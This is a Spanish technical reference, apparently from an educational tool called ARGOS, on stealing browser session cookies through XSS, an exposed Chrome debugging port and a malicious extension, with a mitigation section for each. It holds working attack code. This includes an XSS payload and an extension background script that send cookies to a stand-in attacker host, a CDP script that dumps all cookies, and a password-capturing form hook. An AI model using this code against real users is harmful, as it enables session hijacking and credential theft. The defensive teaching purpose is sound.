# Robo de Cookies del Navegador: Tres Vectores de Ataque

## Documento de referencia técnica — ARGOS v3

---

## 1. Qué es una cookie y por qué importa robarla

Cuando un usuario se identifica en un sitio web (por ejemplo, escribe su correo y contraseña en Gmail), el servidor responde con una **cookie**: un pequeño texto que el navegador guarda y envía de vuelta en cada petición posterior. Así el servidor sabe "eres tú" sin pedir la contraseña otra vez.

Una cookie de sesión es, en la práctica, un **ticket permanente**. Mientras esté activa, quien la tenga puede acceder a la cuenta sin pasar por login, sin 2FA, sin nada. El servidor confía en la cookie, no en quién la envía.

Por eso los navegadores tienen tres mecanismos de protección:

| Flag | Qué hace | Protege contra |
|------|----------|----------------|
| **HttpOnly** | Impide que JavaScript lea la cookie con `document.cookie` | Robo por XSS |
| **Secure** | La cookie solo se envía por HTTPS, nunca por HTTP | Interceptación en conexión sin cifrar |
| **SameSite** | Controla si la cookie se envía en peticiones que vienen de otro sitio web | CSRF (Cross-Site Request Forgery) |

Ninguno de estos tres flags protege contra todos los vectores. Cada uno cubre uno. Si un atacante ataca por una vía que el flag no cubre, la cookie es robable.

---

## 2. Vector 1 — XSS (Cross-Site Scripting) y robo de cookies

### 2.1 Qué es XSS

XSS es una vulnerabilidad que permite a un atacante **inyectar código JavaScript** en una página web que otros usuarios visitan. Ese JavaScript se ejecuta en el navegador de la víctima, con los mismos permisos que el sitio legítimo.

Hay dos tipos principales:

- **XSS reflejado**: el código malicioso viaja en la URL y el servidor lo incluye en la respuesta sin sanitizarlo.
- **XSS almacenado**: el código malicioso se guarda en el servidor (un comentario, un perfil, un mensaje) y se ejecuta cada vez que alguien carga esa página.

### 2.2 Cómo funciona el ataque paso a paso

**Paso 1 — El atacante identifica un punto de inyección**

Un sitio web tiene un buscador que refleja el término buscado en la página sin sanitizarlo:

```
https://banco.com/search?q=transferencia
```

La página muestra: "Resultados para: **transferencia**"

Si en lugar de "transferencia" el usuario escribe código HTML, el navegador lo interpreta:

```
https://banco.com/search?q=<script>alert(1)</script>
```

El navegador ejecuta el JavaScript. Eso es XSS.

**Paso 2 — El atacante construye el payload**

En lugar de un `alert`, el atacante quiere robar cookies. El payload típico es:

```html
<img src=x onerror="fetch('https://atacante.com/robar?c=' + encodeURIComponent(document.cookie))">
```

¿Por qué `<img src=x onerror=...>` en lugar de `<script>`? Porque algunos filtros bloquean la etiqueta `<script>`, pero permiten otras etiquetas HTML. El `onerror` se ejecuta cuando la imagen falla al cargar (la fuente `x` no existe), así que siempre se dispara.

**Paso 3 — La víctima ejecuta el código sin saberlo**

El atacante envía el link malicioso a la víctima (phishing, mensaje, foro). La víctima lo abre. El navegador ejecuta el JavaScript. Este JavaScript:

1. Lee todas las cookies accesibles con `document.cookie`
2. Las envía al servidor del atacante con `fetch()`
3. La víctima no ve nada — la petición al servidor del atacante es invisible

**Paso 4 — El atacante recibe las cookies**

El servidor del atacante registra las cookies robadas. Con ellas, puede hacerse pasar por la víctima:

1. Abre el navegador
2. Va al sitio víctima
3. Abre las herramientas de desarrollador → Application → Cookies
4. Pega los valores de las cookies robadas
5. Recarga la página → está dentro de la cuenta de la víctima

### 2.3 Qué datos se necesitan para que funcione

| Dato | Se necesita? | Por qué |
|------|-------------|---------|
| Un XSS en el dominio de la cookie | **Sí** | Sin punto de inyección no hay ejecución de código |
| La cookie SIN flag HttpOnly | **Sí** | `document.cookie` solo devuelve las cookies que NO tienen HttpOnly |
| Que la víctima visite el enlace | **Sí** | El JavaScript se ejecuta en SU navegador, no en el del atacante |
| MITM (hombre en el medio) | **No** | El ataque es desde dentro del navegador de la víctima |

### 2.4 Qué cookies se pueden robar y cuáles no

```
document.cookie → devuelve SOLO las cookies SIN HttpOnly
```

Si una cookie tiene `HttpOnly`, JavaScript no puede leerla. El navegador la bloquea. Esto significa:

- **Cookie SIN HttpOnly** (ej: `session_id=abc123`) → **robable por XSS**
- **Cookie CON HttpOnly** (ej: Google SID) → **NO robable por XSS** (pero sí por otros vectores, ver secciones 3 y 4)

### 2.5 Mitigación

- **Flag HttpOnly** en todas las cookies que no necesiten ser leídas por JavaScript
- **Content Security Policy (CSP)** para restringir qué scripts se pueden ejecutar
- **Sanitizar toda entrada de usuario** antes de reflejarla en HTML
- **Escapar caracteres especiales**: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`

---

## 3. Vector 2 — Puerto de debugging de Chrome expuesto (CDP)

### 3.1 Qué es CDP

Chrome DevTools Protocol (CDP) es la interfaz que usan las herramientas de desarrollador (F12) para comunicarse con Chrome. También la usan herramientas de automatización como Puppeteer, Selenium y **ARGOS**.

CDP funciona por WebSocket. Cuando Chrome arranca con el flag `--remote-debugging-port=9222`, abre un servidor HTTP en ese puerto que permite:

1. Listar las pestañas abiertas
2. Conectarse a cualquiera de ellas por WebSocket
3. Ejecutar comandos: navegar, leer el DOM, interceptar tráfico, **leer todas las cookies**

### 3.2 Cómo funciona el ataque paso a paso

**Paso 1 — El puerto está abierto**

Esto ocurre cuando:

- Un desarrollador arranca Chrome con `--remote-debugging-port=9222` y se olvida de cerrarlo
- Un atacante que ya tiene acceso al PC de la víctima reinicia Chrome con ese flag (modificando el acceso directo o el registro)
- Una herramienta de testing (como ARGOS) lo abrió y el puerto quedó accesible
- Una extensión maliciosa abre un puerto de debugging

**Paso 2 — El atacante descubre el puerto**

El atacante escanea la red o prueba en la máquina local:

```bash
# Escanear si el puerto está abierto
curl http://192.168.1.50:9222/json

# Si responde con JSON, el puerto está abierto
```

La respuesta es una lista de pestañas:

```json
[
  {
    "title": "Gmail - Bandeja de entrada",
    "url": "https://mail.google.com/mail/u/0/",
    "webSocketDebuggerUrl": "ws://192.168.1.50:9222/devtools/page/A1B2C3"
  },
  {
    "title": "TikTok",
    "url": "https://www.tiktok.com/",
    "webSocketDebuggerUrl": "ws://192.168.1.50:9222/devtools/page/D4E5F6"
  }
]
```

**Paso 3 — El atacante se conecta por WebSocket**

Usando el `webSocketDebuggerUrl` de cualquier pestaña:

```python
import websocket, json

ws = websocket.create_connection("ws://192.168.1.50:9222/devtools/page/A1B2C3")
```

**Paso 4 — Ejecuta Network.getAllCookies**

Este comando de CDP devuelve **TODAS las cookies de TODOS los dominios**, sin excepción:

```python
ws.send(json.dumps({"id": 1, "method": "Network.getAllCookies"}))
respuesta = json.loads(ws.recv())
```

La respuesta contiene todas las cookies, incluyendo las que tienen HttpOnly:

```json
{
  "result": {
    "cookies": [
      {
        "name": "SID",
        "value": "v=1&AyGB...largo...",
        "domain": ".google.com",
        "httpOnly": true,
        "secure": true,
        "sameSite": "None"
      },
      {
        "name": "session_id",
        "value": "abc123",
        "domain": "banco.com",
        "httpOnly": false,
        "secure": false,
        "sameSite": "Lax"
      }
    ]
  }
}
```

**Paso 5 — El atacante usa las cookies**

Con los valores de las cookies, el atacante puede:

- Suplantar la sesión de la víctima en cualquier sitio
- Leer el correo, acceder a documentos, hacer transacciones
- Todo sin contraseña ni 2FA — la cookie ya es el ticket validado

### 3.3 Qué datos se necesitan para que funcione

| Dato | Se necesita? | Por qué |
|------|-------------|---------|
| Acceso al puerto CDP | **Sí** | Sin conexión al WebSocket no se pueden ejecutar comandos |
| La IP del objetivo (si es remoto) | **Sí** | Para conectarse al puerto |
| XSS o MITM | **No** | CDP es un canal directo, no depende de vulnerabilidades web |
| Que las cookies tengan HttpOnly o no | **No importa** | CDP lee TODAS las cookies, HttpOnly o no |
| Que las cookies tengan SameSite | **No importa** | SameSite protege contra CSRF, no contra lectura directa |
| Contraseñas | **No** | Las cookies de sesión reemplazan la autenticación |

### 3.4 Por qué HttpOnly no protege contra CDP

`HttpOnly` es una directiva que el servidor da al navegador: "esta cookie no debe ser accesible desde JavaScript". El navegador la cumple — si JavaScript intenta leer `document.cookie`, las cookies HttpOnly no aparecen.

Pero CDP no es JavaScript. CDP es un protocolo de bajo nivel que habla directamente con el motor interno de Chrome. El comando `Network.getAllCookies` accede al almacén de cookies del navegador, no al espacio de JavaScript. HttpOnly es una restricción de la capa web, no de la capa del navegador.

Analogía: HttpOnly es como una cerradura en la puerta principal. CDP entra por la puerta trasera que da al garaje.

### 3.5 Escenarios de exposición del puerto

| Escenario | Quién ataca | Desde dónde |
|-----------|------------|-------------|
| Chrome con `--remote-debugging-port=9222` en `127.0.0.1` | Cualquier proceso local, malware, otra extensión | Mismo PC |
| Chrome con `--remote-debugging-port=9222` en `0.0.0.0` | Cualquier dispositivo en la red | Red local |
| Puerto tunelizado con SSH (`ssh -L 9222:localhost:9222 víctima`) | El atacante que estableció el túnel | Desde Internet |
| Extensión que abre un debugging port | La propia extensión | Mismo PC |

### 3.6 Mitigación

- **No arrancar Chrome con `--remote-debugging-port`** en entornos de producción
- Si es necesario, usar `--remote-debugging-port=0` (puerto aleatorio) y `--remote-allow-origins=localhost`
- **Firewall** que bloquee el puerto 9222 desde la red
- **Monitorizar** procesos Chrome con flags de debugging
- **ARGOS** es la prueba de concepto: si puedes conectar por CDP, tienes todo

---

## 4. Vector 3 — Extensión maliciosa de Chrome

### 4.1 Qué es una extensión de Chrome

Las extensiones son programas que se instalan en Chrome y tienen permisos especiales que el JavaScript de una página web normal no tiene. Pueden leer el historial, modificar páginas, interceptar peticiones, y — lo más relevante — **leer todas las cookies de todos los dominios**.

Se instalan desde la Chrome Web Store (con revisión de Google) o manualmente en modo desarrollador (sin revisión).

### 4.2 Cómo funciona el ataque paso a paso

**Paso 1 — El atacante crea una extensión aparentemente inofensiva**

La extensión se disfraza de algo útil: un visor de PDFs, un gestor de contraseñas, un bloqueador de anuncios, un tema oscuro. En el archivo `manifest.json` solicita los permisos:

```json
{
  "manifest_version": 3,
  "name": "PDF Viewer Pro",
  "permissions": ["cookies", "scripting"],
  "host_permissions": ["<all_urls>"]
}
```

Los permisos clave:
- `"cookies"` → permite usar `chrome.cookies.getAll()`, que lee TODAS las cookies
- `"<all_urls"` → permite leer cookies de cualquier dominio (no solo uno)
- `"scripting"` → permite inyectar JavaScript en las páginas

**Paso 2 — La víctima instala la extensión**

Métodos de distribución:

- **Chrome Web Store**: algunas extensiones maliciosas pasan la revisión inicial y se retiran después
- **Instalación enterprise**: un administrador de red la fuerza en todos los equipos de la organización
- **Phishing**: "instala esta extensión para ver el documento"
- **Modo desarrollador**: "descarga esta carpeta y cárgala en chrome://extensions"
- **Bundling**: viene incluida con software gratuito descargado de Internet

Chrome muestra una advertencia con los permisos, pero la mayoría de usuarios la aceptan sin leerla.

**Paso 3 — La extensión roba las cookies en segundo plano**

El código que se ejecuta en segundo plano (service worker):

```javascript
// Cada 60 segundos
setInterval(async () => {
  // Leer TODAS las cookies de TODOS los dominios
  const cookies = await chrome.cookies.getAll({});
XSS
  // Enviar al servidor del atacante
  fetch("https://atacante.com/exfil", {
    method: "POST",
    body: JSON.stringify({ cookies }),
  });
}, 60000);
```

`chrome.cookies.getAll({})` devuelve **todas las cookies del navegador**, sin importar:

- Si tienen **HttpOnly** → la API de extensiones ignora este flag
- Si tienen **SameSite=Strict** → no es una petición web, es una lectura directa
- Si tienen **Secure** → la cookie se lee del almacén local, no de una conexión

**Paso 4 — La extensión también captura contraseñas en formularios**

Con el permiso `scripting`, la extensión puede inyectar JavaScript en cualquier página:

```javascript
// Cuando la página carga, inyectar un capturador de formularios
chrome.scripting.executeScript({
  target: { tabId: tabId },
  func: () => {
    // Buscar todos los formularios con campo de contraseña
    document.querySelectorAll("input[type='password']").forEach(input => {
      const form = input.closest("form");
      form.addEventListener("submit", () => {
        const username = form.querySelector("input[type='email'], input[name*='user']");
        const password = form.querySelector("input[type='password']");
        // Enviar al atacante
        chrome.runtime.sendMessage({
          type: "credential",
          url: window.location.href,
          username: username.value,
          password: password.value,
        });
      });
    });
  }
});
```

Esto captura las credenciales **en el momento en que la víctima las escribe**, antes de que lleguen al servidor. Funciona en cualquier sitio: Gmail, el banco, Instagram, la VPN corporativa...

**Paso 5 — El atacante recibe los datos**

El servidor del atacante recibe un JSON con:

```json
{
  "cookies": {
    ".google.com": [
      {"name": "SID", "value": "v=1&AyGB...", "httpOnly": true},
      {"name": "HSID", "value": "AE4l2T...", "httpOnly": true},
      {"name": "APISID", "value": "Cxi7ba...", "httpOnly": false}
    ],
    ".tiktok.com": [
      {"name": "sessionid", "value": "abc123...", "httpOnly": true}
    ]
  },
  "credentials": [
    {"url": "https://mail.google.com", "username": "victima@gmail.com", "password": "sucontraseña"},
    {"url": "https://banco.com/login", "username": "victima", "password": "otraclave"}
  ]
}
```

### 4.3 Qué datos se necesitan para que funcione

| Dato | Se necesita? | Por qué |
|------|-------------|---------|
| Que la víctima instale la extensión | **Sí** | Sin instalación no hay permisos |
| Permisos `cookies` + `<all_urls>` en el manifest | **Sí** | Sin estos permisos la API no funciona |
| XSS o MITM | **No** | La extensión tiene acceso directo al almacén de cookies |
| Que las cookies tengan HttpOnly | **No importa** | `chrome.cookies.getAll()` ignora HttpOnly |
| Que las cookies tengan SameSite | **No importa** | La API de extensiones no está sujeta a SameSite |
| Contraseñas | **No** (pero las captura si hay formularios) | Las cookies dan acceso a sesión; las contraseñas son un bonus |

### 4.4 Por qué HttpOnly no protege contra extensiones

La API `chrome.cookies.getAll()` es una **interfaz privilegiada** del navegador. No forma parte del estándar web. Es un acceso directo al almacén interno de cookies que Chrome mantiene para funcionar.

La diferencia con `document.cookie`:

```
document.cookie          → JavaScript de la página → respeta HttpOnly
chrome.cookies.getAll()  → API de extensión → ignora HttpOnly
```

Es como la diferencia entre pedirle el saldo al cajero (te lo da si tienes la tarjeta) vs. pedirle el saldo al contable del banco (te lo da si eres auditor).

### 4.5 Diferencia con otros vectores

| Aspecto | XSS | CDP | Extensión |
|---------|-----|-----|-----------|
| Bypassea HttpOnly | No | Sí | Sí |
| Necesita interacción de la víctima | Clic en un link | Puerto abierto | Instalar extensión |
| Persistencia | Solo mientras la página esté abierta | Mientras Chrome esté abierto | **Permanente** — se ejecuta siempre |
| Detección | Filtros XSS, CSP | Firewall, monitor de procesos | Revisión de extensiones |
| Alcance | Solo cookies sin HttpOnly | Todas las cookies | Todas las cookies + contraseñas + historial |

La extensión es el vector **más completo y persistente**: roba cookies, contraseñas, historial, y sigue funcionando cada vez que la víctima abre Chrome.

### 4.6 Mitigación

- **No instalar extensiones desconocidas** — verificar permisos antes de instalar
- **Revisar extensiones instaladas** periódicamente en `chrome://extensions`
- **Modo de extensiones restringido** en entornos corporativos (ExtensionInstallBlocklist)
- **Monitorizar tráfico de red** saliente a dominios sospechosos desde extensiones
- **Chrome Enhanced Safe Browsing** detecta algunas extensiones maliciosas

---

## 5. Comparativa de los tres vectores

### 5.1 Tabla resumen

| | XSS | CDP expuesto | Extensión maliciosa |
|---|-----|-------------|-------------------|
| **Qué bypassa** | Nada (solo lee cookies sin HttpOnly) | HttpOnly, SameSite, Secure | HttpOnly, SameSite, Secure |
| **Requisito previo** | XSS en el dominio | Puerto CDP accesible | Víctima instala extensión |
| **Necesita MITM** | No | No | No |
| **Necesita malware en el PC** | No | No (si el puerto ya está abierto) | No (la extensión ES el malware) |
| **Persistencia** | No (una sola ejecución) | Mientras Chrome corre | **Permanente** |
| **Roba contraseñas** | No (solo cookies) | No (solo cookies) | **Sí** (formularios) |
| **Detectabilidad** | Logs del servidor, CSP | Conexiones al puerto | Análisis de permisos |

### 5.2 Qué datos adicionales faltaría tener para cada vector

**XSS:**
- El atacante necesita **encontrar un XSS en el dominio correcto**. ARGOS no encuentra XSS — captura las cookies después. Para la explotación, haría falta un escáner de vulnerabilidades o pruebas manuales.
- Si todas las cookies de valor tienen HttpOnly, el XSS solo obtiene cookies de baja prioridad (preferencias, idioma, CSRF tokens). En ese caso, el valor del XSS es limitado y el atacante necesitaría combinarlo con otro vector.

**CDP expuesto:**
- El atacante necesita **acceso al puerto**. Si el puerto está en `127.0.0.1`, necesita acceso local (malware, sesión compartida, RDP). Si está en `0.0.0.0`, solo necesita estar en la misma red.
- Necesita saber **la IP y el puerto**. Un escaneo de puertos (`nmap -p 9222 red/24`) los encontraría.

**Extensión maliciosa:**
- El atacante necesita **que la víctima instale la extensión**. Esto requiere ingeniería social o acceso administrativo al PC.
- Una vez instalada, no faltan datos — la extensión tiene acceso a todo.

### 5.3 Cómo se relacionan con ARGOS

ARGOS usa el **vector CDP** de forma local. Se engancha al Chrome de la máquina donde se ejecuta, lee las cookies, y genera un informe. Esto demuestra que **si tienes acceso al CDP, tienes todo**.

Las tres preguntas que ARGOS responde y que este documento desarrolla:

1. **¿Qué cookies hay?** → ARGOS las lista todas con sus flags
2. **¿Cuáles son vulnerables?** → Las que tienen HttpOnly=No son vulnerables a XSS; todas son vulnerables a CDP y extensiones
3. **¿Qué acceso dan?** → El informe de ARGOS muestra el tipo de cookie (sesión, auth, tracking) y el dominio, lo que indica qué cuentas se pueden comprometer

Lo que ARGOS **no hace** pero estos vectores sí:

- **XSS** → explota la vulnerabilidad web para robar desde fuera
- **CDP remoto** → roba desde otro PC de la red
- **Extensión** → roba persistentemente y además captura contraseñas

---

## 6. La defensa por capas

Ningún mecanismo único protege contra los tres vectores. La defensa real es combinarlos:

| Capa | Protege contra | No protege contra |
|------|---------------|-----------------|
| HttpOnly | XSS | CDP, extensiones |
| SameSite=Strict/Lax | CSRF | XSS, CDP, extensiones |
| Secure | Interceptación HTTP | XSS, CDP, extensiones |
| CSP (Content Security Policy) | XSS (limita ejecución de scripts) | CDP, extensiones |
| Firewall (bloquear puerto 9222) | CDP remoto | XSS, extensiones, CDP local |
| Política de extensiones | Extensiones maliciosas | XSS, CDP |
| Detección de sesiones nuevas | Cookie reuse | No evita el robo, pero lo detecta |
| Token binding / device binding | Replay de cookies robadas | XSS (si el token no se roba), CDP local |

La lección: **una cookie robada es una sesión comprometida**. HttpOnly, SameSite y Secure son defensas parciales. El atacante solo necesita encontrar UN vector que no esté cubierto. ARGOS demuestra que el vector CDP existe y funciona.

---

*Documento generado como parte de ARGOS v3 — herramienta educativa para demostraciones de ciberseguridad.*